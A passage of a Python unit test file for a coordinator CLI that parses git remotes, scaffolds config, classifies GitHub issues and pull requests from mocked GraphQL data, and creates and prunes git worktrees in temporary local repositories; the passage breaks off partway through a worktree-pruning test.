# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Unit tests for skills/coordinator/scripts/coord_cli.py."""

from __future__ import annotations

import importlib.util
import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout
from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from unittest import mock

import _support  # noqa: F401  (keeps git off the network for every test)

REPO_ROOT = Path(__file__).resolve().parents[2]
COORD_CLI_PATH = REPO_ROOT / "skills" / "coordinator" / "scripts" / "coord_cli.py"


def load_coord_cli():
    if not COORD_CLI_PATH.is_file():
        raise FileNotFoundError(f"Missing CLI script at {COORD_CLI_PATH}")
    spec = importlib.util.spec_from_file_location("coord_cli", COORD_CLI_PATH)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules["coord_cli"] = module
    spec.loader.exec_module(module)
    return module


def _offline_rest(*_args: Any, **_kwargs: Any) -> Any:
    raise RuntimeError("mock rest offline")


def init_git_repo(
    root: Path, remote_url: str = "https://github.com/acme-org/widget-api.git"
) -> None:
    subprocess.run(["git", "init", "-b", "main", str(root)], check=True, capture_output=True)
    subprocess.run(
        ["git", "-C", str(root), "config", "user.email", "dev@example.com"],
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "-C", str(root), "config", "user.name", "Dev User"],
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "-C", str(root), "config", "commit.gpgsign", "false"],
        check=True,
        capture_output=True,
    )
    if remote_url:
        subprocess.run(
            ["git", "-C", str(root), "remote", "add", "origin", remote_url],
            check=True,
            capture_output=True,
        )


class RepoDiscoveryAndInitTests(unittest.TestCase):
    def setUp(self) -> None:
        self.cli = load_coord_cli()

    def test_parse_git_remote_urls(self) -> None:
        https_gh = self.cli.parse_git_remote_url(
            "https://github.com/GoogleCloudLabs/sample-app.git"
        )
        self.assertEqual(https_gh.host, "github.com")
        self.assertEqual(https_gh.owner, "GoogleCloudLabs")
        self.assertEqual(https_gh.name, "sample-app")
        self.assertEqual(https_gh.repo_slug, "GoogleCloudLabs/sample-app")
        self.assertEqual(https_gh.web_base_url, "https://github.com/GoogleCloudLabs/sample-app")
        self.assertEqual(https_gh.gh_repo_arg, "GoogleCloudLabs/sample-app")

        scp_ghe = self.cli.parse_git_remote_url(
            "git@git.enterprise.example:platform/core-service.git"
        )
        self.assertEqual(scp_ghe.host, "git.enterprise.example")
        self.assertEqual(scp_ghe.owner, "platform")
        self.assertEqual(scp_ghe.name, "core-service")
        self.assertEqual(scp_ghe.repo_slug, "platform/core-service")
        self.assertEqual(
            scp_ghe.web_base_url, "https://git.enterprise.example/platform/core-service"
        )
        self.assertEqual(scp_ghe.gh_repo_arg, "git.enterprise.example/platform/core-service")

        ssh_port = self.cli.parse_git_remote_url(
            "ssh://git@scm.example.org:2222/data-team/pipeline/"
        )
        self.assertEqual(ssh_port.host, "scm.example.org")
        self.assertEqual(ssh_port.repo_slug, "data-team/pipeline")
        self.assertEqual(ssh_port.web_base_url, "https://scm.example.org/data-team/pipeline")

    def test_resolve_gh_cli_precedence(self) -> None:
        with mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("COORDINATOR_GH_CLI", None)
            self.assertEqual(self.cli.resolve_gh_cli(None, {}), "gh")
            self.assertEqual(self.cli.resolve_gh_cli(None, {"gh_cli": "custom-gh"}), "custom-gh")
            os.environ["COORDINATOR_GH_CLI"] = "env-gh"
            self.assertEqual(self.cli.resolve_gh_cli(None, {"gh_cli": "custom-gh"}), "env-gh")
            self.assertEqual(self.cli.resolve_gh_cli("flag-gh", {"gh_cli": "custom-gh"}), "flag-gh")

    def test_detect_default_gate_command(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "pyproject.toml").write_text("[tool.pytest.ini_options]\n", encoding="utf-8")
            self.assertEqual(self.cli.detect_default_gate_command(root), "python3 -m pytest")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "pyproject.toml").write_text("[project]\nname = 'pkg'\n", encoding="utf-8")
            self.assertEqual(
                self.cli.detect_default_gate_command(root),
                "python3 -m unittest discover",
            )

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "package.json").write_text(
                json.dumps({"scripts": {"test": "node --test"}}), encoding="utf-8"
            )
            self.assertEqual(self.cli.detect_default_gate_command(root), "npm test")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "Cargo.toml").write_text("[package]\nname = 'demo'\n", encoding="utf-8")
            self.assertEqual(self.cli.detect_default_gate_command(root), "cargo test")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "go.mod").write_text("module example.com/demo\n", encoding="utf-8")
            self.assertEqual(self.cli.detect_default_gate_command(root), "go test ./...")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "Makefile").write_text("test:\n\techo ok\n", encoding="utf-8")
            self.assertEqual(self.cli.detect_default_gate_command(root), "make test")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            scripts_dir = root / "scripts"
            scripts_dir.mkdir()
            (scripts_dir / "check.sh").write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")
            self.assertEqual(self.cli.detect_default_gate_command(root), "./scripts/check.sh")

    def test_init_scaffolds_config_and_pitfalls_idempotently(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            (root / "go.mod").write_text(
                "module github.com/acme-org/widget-api\n", encoding="utf-8"
            )

            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = self.cli.main(["init", "--repo", str(root), "--json"])
            self.assertEqual(rc, 0)
            payload = json.loads(buf.getvalue())

            cfg_path = root / ".agents" / "coordinator" / "coordinator.json"
            pitfalls_path = root / ".agents" / "coordinator" / "review-pitfalls.md"
            runtime_gitignore = root / ".agents" / "coordinator" / "runtime" / ".gitignore"
            self.assertTrue(cfg_path.is_file())
            self.assertTrue(pitfalls_path.is_file())
            self.assertTrue(runtime_gitignore.is_file())
            self.assertIn("coordinator.json", " ".join(payload["created"]))

            cfg_data = json.loads(cfg_path.read_text(encoding="utf-8"))
            self.assertEqual(cfg_data["gate_command"], "go test ./...")
            self.assertEqual(cfg_data["gh_cli"], "gh")
            self.assertEqual(cfg_data["base_branch"], "main")

            # Customizing files should not be overwritten on a repeat init without --force
            pitfalls_path.write_text("# Custom Pitfall\n- Keep custom note\n", encoding="utf-8")
            buf2 = io.StringIO()
            with redirect_stdout(buf2):
                rc2 = self.cli.main(["init", "--repo", str(root), "--json"])
            self.assertEqual(rc2, 0)
            self.assertIn("Keep custom note", pitfalls_path.read_text(encoding="utf-8"))

            # Passing --force overwrites with fresh starter files
            buf3 = io.StringIO()
            with redirect_stdout(buf3):
                rc3 = self.cli.main(["init", "--repo", str(root), "--force", "--json"])
            self.assertEqual(rc3, 0)
            self.assertNotIn("Keep custom note", pitfalls_path.read_text(encoding="utf-8"))

            # Verify `info --json` discovers repo + config cleanly
            info_buf = io.StringIO()
            with redirect_stdout(info_buf):
                rc_info = self.cli.main(["--repo-dir", str(root), "info", "--json"])
            self.assertEqual(rc_info, 0)
            info = json.loads(info_buf.getvalue())
            self.assertEqual(info["repo_slug"], "acme-org/widget-api")
            self.assertEqual(info["web_base_url"], "https://github.com/acme-org/widget-api")
            self.assertEqual(info["gate_command"], "go test ./...")

    def test_config_file_flag_and_env_fallbacks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            repo_root = base / "isolated-clone"
            repo_root.mkdir()
            init_git_repo(repo_root, "https://github.com/acme-org/widget-api.git")

            staged_dir = base / "staged-config"
            staged_dir.mkdir()
            env_cfg_path = staged_dir / "env-coordinator.json"
            flag_cfg_path = staged_dir / "flag-coordinator.json"
            staged_pitfalls = staged_dir / "review-pitfalls.md"

            env_cfg_path.write_text(
                json.dumps(
                    {
                        "gh_cli": "env-gh-cli",
                        "owner_login": "env-owner",
                        "default_reviewers": ["rev-a", "rev-b"],
                        "gate_command": "pytest -q tests/env",
                    }
                ),
                encoding="utf-8",
            )
            flag_cfg_path.write_text(
                json.dumps(
                    {
                        "gh_cli": "flag-gh-cli",
                        "owner_login": "flag-owner",
                        "default_reviewers": ["rev-flag"],
                        "gate_command": "pytest -q tests/flag",
                    }
                ),
                encoding="utf-8",
            )
            staged_pitfalls.write_text("# Staged Pitfalls\n- Rule 1\n", encoding="utf-8")

            # 1. Env fallback works when repo has no committed .agents/coordinator/ directory
            with mock.patch.dict(
                os.environ,
                {
                    "COORDINATOR_CONFIG_PATH": str(env_cfg_path),
                    "COORDINATOR_PITFALLS_PATH": str(staged_pitfalls),
                },
                clear=False,
            ):
                os.environ.pop("COORDINATOR_GH_CLI", None)
                buf_env = io.StringIO()
                with redirect_stdout(buf_env):
                    rc_env = self.cli.main(["--repo-dir", str(repo_root), "info", "--json"])
                self.assertEqual(rc_env, 0)
                info_env = json.loads(buf_env.getvalue())
                self.assertEqual(info_env["gh_cli"], "env-gh-cli")
                self.assertEqual(info_env["owner_login"], "env-owner")
                self.assertEqual(info_env["default_reviewers"], ["rev-a", "rev-b"])
                self.assertEqual(info_env["gate_command"], "pytest -q tests/env")
                self.assertEqual(info_env["config_path"], str(env_cfg_path.resolve()))
                self.assertEqual(info_env["pitfalls_path"], str(staged_pitfalls.resolve()))

                # 2. Explicit --config-file overrides COORDINATOR_CONFIG_PATH
                buf_flag = io.StringIO()
                with redirect_stdout(buf_flag):
                    rc_flag = self.cli.main(
                        [
                            "--repo-dir",
                            str(repo_root),
                            "--config-file",
                            str(flag_cfg_path),
                            "info",
                            "--json",
                        ]
                    )
                self.assertEqual(rc_flag, 0)
                info_flag = json.loads(buf_flag.getvalue())
                self.assertEqual(info_flag["gh_cli"], "flag-gh-cli")
                self.assertEqual(info_flag["owner_login"], "flag-owner")
                self.assertEqual(info_flag["default_reviewers"], ["rev-flag"])
                self.assertEqual(info_flag["gate_command"], "pytest -q tests/flag")
                self.assertEqual(info_flag["config_path"], str(flag_cfg_path.resolve()))

            # 3. Missing explicit --config-file fails loudly
            with self.assertRaises(SystemExit):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(repo_root),
                        "--config-file",
                        str(staged_dir / "does-not-exist.json"),
                        "info",
                        "--json",
                    ]
                )


class BacklogAndPrEnrichmentTests(unittest.TestCase):
    def setUp(self) -> None:
        self.cli = load_coord_cli()

    def test_backlog_classifies_issues_and_locks_without_project_board(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            cfg_dir = root / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "owner_login": "leaddev",
                        "teammate_logins": ["alice"],
                        "nit_collector_issues": {"1": 99},
                    }
                ),
                encoding="utf-8",
            )

            fake_prs = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 50,
                                    "title": "feat: add auth middleware (#10)",
                                    "body": "Closes #10",
                                    "headRefName": "feat/10-auth",
                                    "isDraft": True,
                                    "files": {
                                        "nodes": [
                                            {"path": "src/auth.py"},
                                            {"path": "src/router.py"},
                                        ]
                                    },
                                },
                                {
                                    "number": 51,
                                    "title": "feat: rate limiter (#11)",
                                    "body": "Fixes #11",
                                    "headRefName": "feat/11-rate-limit",
                                    "isDraft": False,
                                    "files": {"nodes": [{"path": "src/router.py"}]},
                                },
                            ]
                        }
                    }
                }
            }
            fake_issues = {
                "data": {
                    "repository": {
                        "issues": {
                            "pageInfo": {"hasNextPage": False, "endCursor": None},
                            "nodes": [
                                {
                                    "id": "I_10",
                                    "number": 10,
                                    "title": "Add auth middleware",
                                    "body": "",
                                    "milestone": {"title": "M1"},
                                    "assignees": {"nodes": [{"login": "leaddev"}]},
                                    "labels": {"nodes": [{"name": "area:auth"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_11",
                                    "number": 11,
                                    "title": "Add rate limiter",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": []},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_12",
                                    "number": 12,
                                    "title": "Ready slice with no blockers",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "area:api"}]},
                                    "parent": {"number": 99, "title": "Epic 1"},
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_13",
                                    "number": 13,
                                    "title": "Soft ready stacked on #10",
                                    "body": "## Blocked by\n- #10\n",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": []},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_14",
                                    "number": 14,
                                    "title": "Hard blocked on #12",
                                    "body": "Blocked by: #12",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": []},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_15",
                                    "number": 15,
                                    "title": "Manual IAM provisioning",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "ready-for-human"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_16",
                                    "number": 16,
                                    "title": "Teammate slice",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": [{"login": "alice"}]},
                                    "labels": {"nodes": []},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                                {
                                    "id": "I_99",
                                    "number": 99,
                                    "title": "Epic 1 Nit Collector",
                                    "body": "",
                                    "milestone": None,
                                    "assignees": {"nodes": []},
                                    "labels": {"nodes": [{"name": "epic"}]},
                                    "parent": None,
                                    "blockedBy": {"nodes": []},
                                },
                            ],
                        }
                    }
                }
            }

            def fake_gql(query: str, **kwargs):
                if "pullRequests(" in query:
                    return fake_prs
                if "issues(" in query:
                    return fake_issues
                raise AssertionError(f"Unexpected GraphQL query without project_id: {query}")

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())

            self.assertEqual([r["number"] for r in out["dispatchable_ready"]], [12])
            self.assertEqual([r["number"] for r in out["soft_ready"]], [13])
            self.assertEqual([r["number"] for r in out["in_flight_pr"]], [10, 11])
            self.assertEqual([r["number"] for r in out["blocked"]], [14])
            self.assertEqual([r["number"] for r in out["human_only"]], [15])
            self.assertEqual([r["number"] for r in out["teammate_lane"]], [16])
            self.assertEqual([r["number"] for r in out["epics_and_trackers"]], [99])
            self.assertEqual(out["in_flight_files"]["src/router.py"], [50, 51])
            self.assertEqual(out["in_flight_files"]["src/auth.py"], [50])

    def test_prs_enrichment_settle_bounce_origin_and_human_escape(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            cfg_dir = root / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "auto_merge": True,
                        "ignored_check_names": ["org/policy-gate"],
                        "shared_contract_patterns": ["pyproject.toml", "schema/**"],
                    }
                ),
                encoding="utf-8",
            )

            # PR 101: Ready PR with CI settled > 5m, APPROVED, CLEAN -> READY_TO_MERGE
            # PR 102: Ready PR with Adversarial LGTM on abc1234, then bob requested changes
            # PR 103: Ready PR with CI green only 60s ago -> WAITING_5M_BOT_SETTLE
            oid_101 = "1111111" + ("a" * 33)
            oid_102 = "abc1234" + ("b" * 33)
            oid_103 = "3333333" + ("c" * 33)
            chk_ok = {
                "__typename": "CheckRun",
                "name": "unit-tests",
                "status": "COMPLETED",
                "conclusion": "SUCCESS",
                "startedAt": "2026-11-07T12:01:00Z",
                "completedAt": "2026-11-07T12:02:00Z",
            }
            chk_recent = {
                "__typename": "CheckRun",
                "name": "unit-tests",
                "status": "COMPLETED",
                "conclusion": "SUCCESS",
                "startedAt": "2026-11-07T12:28:30Z",
                "completedAt": "2026-11-07T12:29:00Z",
            }
            ctx_ignored = {
                "__typename": "StatusContext",
                "context": "org/policy-gate",
                "state": "PENDING",
                "createdAt": "2026-11-07T12:02:00Z",
            }
            fake_prs_resp = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                {
                                    "number": 101,
                                    "title": "feat: leaf endpoint (#21)",
                                    "body": "Closes #21",
                                    "url": "https://github.com/acme-org/widget-api/pull/101",
                                    "isDraft": False,
                                    "reviewDecision": "APPROVED",
                                    "mergeStateStatus": "CLEAN",
                                    "baseRefName": "main",
                                    "headRefName": "feat/21-leaf",
                                    "headRefOid": oid_101,
                                    "author": {"login": "leaddev"},
                                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                                    "closingIssuesReferences": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [
                                            {
                                                "number": 21,
                                                "labels": {
                                                    "pageInfo": {"hasNextPage": False},
                                                    "nodes": [],
                                                },
                                            }
                                        ],
                                    },
                                    "assignees": {"nodes": [{"login": "leaddev"}]},
                                    "reviewRequests": {"nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": oid_101,
                                                    "committedDate": "2026-11-07T12:00:00Z",
                                                    "statusCheckRollup": {
                                                        "state": "SUCCESS",
                                                        "contexts": {
                                                            "nodes": [chk_ok, ctx_ignored]
                                                        },
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewThreads": {"nodes": []},
                                    "reviews": {
                                        "nodes": [
                                            {
                                                "id": "R_1",
                                                "databaseId": 1,
                                                "state": "APPROVED",
                                                "submittedAt": "2026-11-07T12:10:00Z",
                                                "authorAssociation": "COLLABORATOR",
                                                "author": {"login": "alice"},
                                                "commit": {"oid": oid_101},
                                                "body": "LGTM",
                                            }
                                        ]
                                    },
                                    "comments": {
                                        "nodes": [
                                            {
                                                "databaseId": 10,
                                                "authorAssociation": "OWNER",
                                                "author": {"login": "leaddev"},
                                                "createdAt": "2026-11-07T12:05:00Z",
                                                "body": (
                                                    "### Adversarial Review — Round 1"
                                                    " (`1111111`) — LGTM\n\nVerified all checks."
                                                ),
                                            }
                                        ]
                                    },
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "src/leaf.py"}],
                                    },
                                },
                                {
                                    "number": 102,
                                    "title": "feat: schema migration (#22)",
                                    "body": "Closes #22",
                                    "url": "https://github.com/acme-org/widget-api/pull/102",
                                    "isDraft": False,
                                    "reviewDecision": "CHANGES_REQUESTED",
                                    "mergeStateStatus": "BLOCKED",
                                    "baseRefName": "main",
                                    "headRefName": "feat/22-schema",
                                    "headRefOid": oid_102,
                                    "author": {"login": "leaddev"},
                                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                                    "closingIssuesReferences": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [
                                            {
                                                "number": 22,
                                                "labels": {
                                                    "pageInfo": {"hasNextPage": False},
                                                    "nodes": [],
                                                },
                                            }
                                        ],
                                    },
                                    "assignees": {"nodes": [{"login": "leaddev"}]},
                                    "reviewRequests": {"nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": oid_102,
                                                    "committedDate": "2026-11-07T12:00:00Z",
                                                    "statusCheckRollup": {
                                                        "state": "SUCCESS",
                                                        "contexts": {"nodes": [chk_ok]},
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewThreads": {"nodes": []},
                                    "reviews": {
                                        "nodes": [
                                            {
                                                "id": "R_2",
                                                "databaseId": 2,
                                                "state": "CHANGES_REQUESTED",
                                                "submittedAt": "2026-11-07T12:20:00Z",
                                                "authorAssociation": "COLLABORATOR",
                                                "author": {"login": "bob"},
                                                "commit": {"oid": oid_102},
                                                "body": "Nullable column order breaks reader.",
                                            }
                                        ]
                                    },
                                    "comments": {
                                        "nodes": [
                                            {
                                                "databaseId": 20,
                                                "authorAssociation": "OWNER",
                                                "author": {"login": "leaddev"},
                                                "createdAt": "2026-11-07T11:50:00Z",
                                                "body": (
                                                    "### Adversarial Review — Round 1"
                                                    " (`9999999`) — Changes Needed\n"
                                                    "ORIGIN: WEAK_TESTS\n"
                                                    "**Blocking Issues**\n- B1: add edge test\n"
                                                ),
                                            },
                                            {
                                                "databaseId": 21,
                                                "authorAssociation": "OWNER",
                                                "author": {"login": "leaddev"},
                                                "createdAt": "2026-11-07T12:05:00Z",
                                                "body": (
                                                    "### Adversarial Review — Round 2"
                                                    " (`abc1234`) — LGTM\nAll fixed."
                                                ),
                                            },
                                        ]
                                    },
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [
                                            {"path": "schema/users.sql"},
                                            {"path": "src/shared.py"},
                                        ],
                                    },
                                },
                                {
                                    "number": 103,
                                    "title": "feat: settling PR (#23)",
                                    "body": "Closes #23",
                                    "url": "https://github.com/acme-org/widget-api/pull/103",
                                    "isDraft": False,
                                    "reviewDecision": "APPROVED",
                                    "mergeStateStatus": "CLEAN",
                                    "baseRefName": "main",
                                    "headRefName": "feat/23-settle",
                                    "headRefOid": oid_103,
                                    "author": {"login": "leaddev"},
                                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                                    "closingIssuesReferences": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [
                                            {
                                                "number": 23,
                                                "labels": {
                                                    "pageInfo": {"hasNextPage": False},
                                                    "nodes": [],
                                                },
                                            }
                                        ],
                                    },
                                    "assignees": {"nodes": []},
                                    "reviewRequests": {"nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": oid_103,
                                                    "committedDate": "2026-11-07T12:28:00Z",
                                                    "statusCheckRollup": {
                                                        "state": "SUCCESS",
                                                        "contexts": {"nodes": [chk_recent]},
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviewThreads": {"nodes": []},
                                    "reviews": {"nodes": []},
                                    "comments": {"nodes": []},
                                    "files": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [{"path": "src/shared.py"}],
                                    },
                                },
                            ]
                        }
                    }
                }
            }

            fixed_now = self.cli.parse_iso_timestamp("2026-11-07T12:30:00Z")
            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", return_value=fake_prs_resp),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                mock.patch.object(self.cli, "_utc_now", return_value=fixed_now),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "prs", "--no-fetch", "--json"])
            self.assertEqual(rc, 0)
            prs = {p["number"]: p for p in json.loads(buf.getvalue())}

            self.assertEqual(prs[101]["next_action"], "READY_TO_MERGE")
            self.assertTrue(prs[101]["ci_settled_5m"])
            self.assertTrue(prs[101]["adv_lgtm_on_head"])
            self.assertFalse(prs[101]["touches_shared_contract"])
            self.assertFalse(prs[101]["human_escape"])

            self.assertEqual(prs[102]["next_action"], "CHANGES_REQUESTED_NEEDS_FIX")
            self.assertTrue(prs[102]["touches_shared_contract"])
            self.assertTrue(prs[102]["human_escape"])
            self.assertEqual(prs[102]["human_escape_reviewers"], ["bob"])
            self.assertEqual(prs[102]["adv_bounce_origins"], ["WEAK_TESTS"])
            self.assertEqual(
                prs[102]["overlapping_open_prs"],
                [{"pr": 103, "files": ["src/shared.py"]}],
            )

            self.assertIn("WAITING_5M_BOT_SETTLE", prs[103]["next_action"])
            self.assertEqual(prs[103]["settle_seconds_remaining"], 240)
            self.assertFalse(prs[103]["ci_settled_5m"])

    def test_pure_main_merge_exemption_and_trial_merge_gate(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bare = Path(tmp) / "origin.git"
            work = Path(tmp) / "repo"
            subprocess.run(
                ["git", "init", "--bare", "-b", "main", str(bare)], check=True, capture_output=True
            )
            init_git_repo(work, str(bare))

            (work / "a.py").write_text("A = 1\n", encoding="utf-8")
            (work / "b.py").write_text("B = 1\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "-u", "origin", "main"],
                check=True,
                capture_output=True,
            )

            # Create feature branch touching only a.py
            subprocess.run(
                ["git", "-C", str(work), "checkout", "-b", "feat/1-a"],
                check=True,
                capture_output=True,
            )
            (work / "a.py").write_text("A = 2\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "commit", "-am", "feat a"], check=True, capture_output=True
            )
            adv_oid = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

            # Advance main on disjoint file b.py
            subprocess.run(
                ["git", "-C", str(work), "checkout", "main"], check=True, capture_output=True
            )
            (work / "b.py").write_text("B = 2\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "commit", "-am", "main b"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "origin", "main"], check=True, capture_output=True
            )

            # Disjoint advancement on main -> needs_trial_merge_gate should be False!
            rel_before = self.cli.inspect_main_relation(
                work,
                adv_oid,
                ["a.py"],
                False,
                base_branch="main",
                shared_patterns=["pyproject.toml"],
            )
            self.assertFalse(rel_before["contains_origin_main"])
            self.assertFalse(rel_before["needs_trial_merge_gate"])

            # Merge origin/main cleanly into feat/1-a -> pure_main_merge_since_adv_lgtm is True
            subprocess.run(
                ["git", "-C", str(work), "checkout", "feat/1-a"], check=True, capture_output=True
            )
            subprocess.run(
                ["git", "-C", str(work), "merge", "--no-edit", "origin/main"],
                check=True,
                capture_output=True,
            )
            merged_head = subprocess.run(
                ["git", "-C", str(work), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()
            self.assertTrue(
                self.cli.is_pure_main_merge_since_adv_lgtm(
                    work,
                    adv_oid[:7],
                    merged_head,
                    ["a.py"],
                    base_branch="main",
                )
            )


class WorktreeVerifyNitAndBoardTests(unittest.TestCase):
    def setUp(self) -> None:
        self.cli = load_coord_cli()

    def test_worktrees_create_zdiff3_rerere_and_prune_keeps_zero_commit_worktree(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bare = Path(tmp) / "origin.git"
            work = Path(tmp) / "widget-api"
            subprocess.run(
                ["git", "init", "--bare", "-b", "main", str(bare)],
                check=True,
                capture_output=True,
            )
            init_git_repo(work, str(bare))
            (work / "app.py").write_text("X = 1\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(work), "add", "."],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "initial"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "-u", "origin", "main"],
                check=True,
                capture_output=True,
            )

            # Create worktree for issue #42
            create_buf = io.StringIO()
            with redirect_stdout(create_buf):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "worktrees",
                        "--create",
                        "42",
                        "auth-guard",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 0)
            created = json.loads(create_buf.getvalue())
            wt_path = Path(created["path"])
            self.assertTrue(wt_path.is_dir())
            self.assertEqual(created["branch"], "feat/42-auth-guard")

            # Verify zdiff3 and rerere git settings were configured automatically
            zdiff = subprocess.run(
                ["git", "-C", str(wt_path), "config", "--get", "merge.conflictStyle"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()
            rerere = subprocess.run(
                ["git", "-C", str(wt_path), "config", "--get", "rerere.enabled"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()
            self.assertEqual(zdiff, "zdiff3")
            self.assertEqual(rerere, "true")

            # Create a second worktree #43 with an unmerged commit -> should be HOLD_UNMERGED
            buf_43 = io.StringIO()
            with redirect_stdout(buf_43):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "worktrees",
                        "--create",
                        "43",
                        "unmerged",
                        "--json",
                    ]
                )
            wt_43 = Path(json.loads(buf_43.getvalue())["path"])
            (wt_43 / "unmerged.py").write_text("U = 1\n", encoding="utf-8")
            subprocess.run(
                ["git", "-C", str(wt_43), "add", "."],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(wt_43), "commit", "-m", "wip"],
                check=True,
                capture_output=True,
            )

            # Simulate a leftover `swarm-dev-41-00000001` ref after `swarm kill` removed its dir
            subprocess.run(
                ["git", "-C", str(work), "branch", "swarm-dev-41-00000001", "main"],
                check=True,
                capture_output=True,
            )

            # wt_path (#42) has no commits past origin/main. It looks "already merged" to
            # git, but it is most often a worker that has just started, so it must be kept.
            # wt_43 has an unmerged commit -> HOLD_UNMERGED.
            prune_buf = io.StringIO()
            with redirect_stdout(prune_buf):
                rc_prune = self.cli.main(
                    [
